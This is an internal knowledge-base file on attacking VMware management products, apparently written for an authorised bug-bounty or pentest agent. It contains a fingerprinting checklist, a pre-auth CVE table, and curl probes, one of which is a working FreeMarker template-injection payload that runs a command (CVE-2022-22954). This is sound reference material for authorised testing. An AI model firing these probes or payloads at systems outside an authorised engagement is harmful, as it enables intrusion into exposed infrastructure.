# VMware vSphere / vCenter / Workspace ONE / Aria — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model

Internet-exposed VMware management-plane products (vCenter, Workspace ONE Access, Aria/vRealize,
Horizon View) are a recurring, slow-to-patch perimeter surface. The entire catalog of
high-impact CVEs here is **pre-auth and network-reachable** — fingerprint the product/version
first, map to the CVE table, and treat any current-minus-one patch level as a same-day Critical
callout, not a Medium info-disclosure. Internal-only vCenter (reachable only via VPN) is out of
scope per the external-only boundary — document and stop.

## Testing Checklist

1. Fingerprint via banner/paths: `/ui`, `/ui/login`, `/websso/SAML2/Metadata`, `/sdk`, `/mob`
   (Managed Object Browser), Workspace ONE `/SAAS*`, Aria `/vco*`/`/orchestrator`/`/lcm/api/v1`.
2. Pull build/version: `/sdk/vimServiceVersions.xml`, `/api/appliance/system/version`, TLS cert
   SAN (`vcenter`/`vsphere`/`vcsa`/`psc`), `/ui/login` page source `build[^"]{0,40}`.
3. Map version → CVE applicability via the matrix below; test detection-only probes before any
   exploitation attempt.
4. MOB reachability: `curl -skI https://$TARGET/mob` — `200` unauthenticated is a High
   (full topology disclosure) on its own.
5. SSO/vmdir: pull `/websso/SAML2/Metadata/vsphere.local`, try anonymous LDAP bind to
   vmdir (389/636) if exposed.
6. Default creds — test **≤2 attempts per account**, lockout is aggressive (often 3 attempts →
   60s or permanent lockout on `administrator@vsphere.local`). Only attempt with a
   high-confidence guess or breach-corpus credential.
7. Workspace ONE SAML SP metadata (`/SAAS/API/1.0/GET/metadata/idp.xml`) → fingerprint the
   federating IdP → consider `saml.md` XSW chain if the IdP is also in scope.

## Technique / Payload Library — CVE matrix (external pre-auth, sorted by historical impact)

| CVE | Affected | Vector |
|---|---|---|
| CVE-2024-37085 | ESXi AD-joined | "ESX Admins" group auto-admin bypass |
| CVE-2023-34048 | vCenter 7/8 | DCE/RPC pre-auth heap OOB write → RCE (APT-exploited, UNC3886, ~1.5yr 0-day) |
| CVE-2023-20887 | Aria Operations for Networks | Pre-auth command injection → RCE |
| CVE-2022-31656/31659 | Workspace ONE Access 21.x | Pre-auth SSRF + auth bypass, chained |
| CVE-2022-22954 | Workspace ONE Access | Pre-auth FreeMarker SSTI → RCE |
| CVE-2022-22972 | Workspace ONE / Identity Manager | Host-header auth bypass (SSRF-into-self) |
| CVE-2021-22005 | vCenter 6.7/7.0 | Analytics service pre-auth file upload → RCE |
| CVE-2021-21985 | vCenter vSAN plugin | Pre-auth RCE via reflection + SSRF primitive |
| CVE-2021-21972 | vCenter vRealize plugin | `/ui/vropspluginui/rest/services/uploadova` pre-auth file upload → RCE |
| CVE-2020-3992 / CVE-2021-21974 | ESXi OpenSLP (TCP 427) | Pre-auth UAF/heap overflow → root (ESXiArgs 2023 ransomware vector) |

Detection-only probe for CVE-2021-21972 (do NOT execute the upload without explicit sign-off):
```bash
curl -sk -o /dev/null -w "%{http_code}\n" "https://$TARGET/ui/vropspluginui/rest/services/uploadova"
# 405 → endpoint exists, candidate vulnerable; 404/401 → patched
```

Detection-only probe for CVE-2022-22954 (Workspace ONE SSTI) — canary + baseline diff, never a
bare `uid=` as proof:
```bash
curl -sk -o /tmp/baseline.txt -w "%{http_code}\n" "https://$TARGET/catalog-portal/ui/oauth/verify?error=&deviceUdid=probe"
CANARY="VCTR$(head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
curl -sk "https://$TARGET/catalog-portal/ui/oauth/verify?error=&deviceUdid=\${\"freemarker.template.utility.Execution\"?new()(\"echo ${CANARY}; id\")}"
# Confirmed only if $CANARY is echoed AND uid= output is absent from the baseline.
```

## Known False-Positive Patterns

- A bare `uid=` in the response with no unique canary is NOT confirmation of RCE — WAF/error
  pages can coincidentally contain that string.
- Version-banner-stripped servers are a defensive positive, not evidence of "not vulnerable" —
  keep testing with behavioral fingerprints (path probes, response timing).
- Patch inference from a single CVE path returning 404 is unreliable — patches deploy unevenly;
  test 3+ CVE paths per vendor before concluding patched.
- SAML metadata reachable on a fully-patched appliance is still its own attack surface (XSW,
  signature-stripping) — not covered by "the CVE is patched."

## Evidence Requirements

- Version/build fingerprint evidence (banner, cert SAN, or `/sdk` response) tying the target to
  a specific vulnerable build.
- For the CVE-2022-22954 class: baseline response + canary-echo response pair showing the exact
  diff.
- `sts`-equivalent proof of auth (session token / MOB walk) for any post-cred access, read-only.
- Explicit note if default-credential testing was attempted — attempt count and lockout state.

## Related Writeups

- `cross-site-scripting-xss-vmware-official-vcdx-reflected-xss` — unrelated bug class (reflected
  XSS) but confirms VMware's official properties are an active bounty surface; not a vCenter
  CVE-chain example. No disclosed public writeup for the pre-auth RCE chains above was found in
  this corpus — all CVE/disclosure citations below come from the vendored skills2 source file.

## Sources

- `skills2/vmware-vcenter-attack/SKILL.md` (includes full VMSA/CISA KEV/researcher citations per
  CVE — preserved there for report-writing attribution)
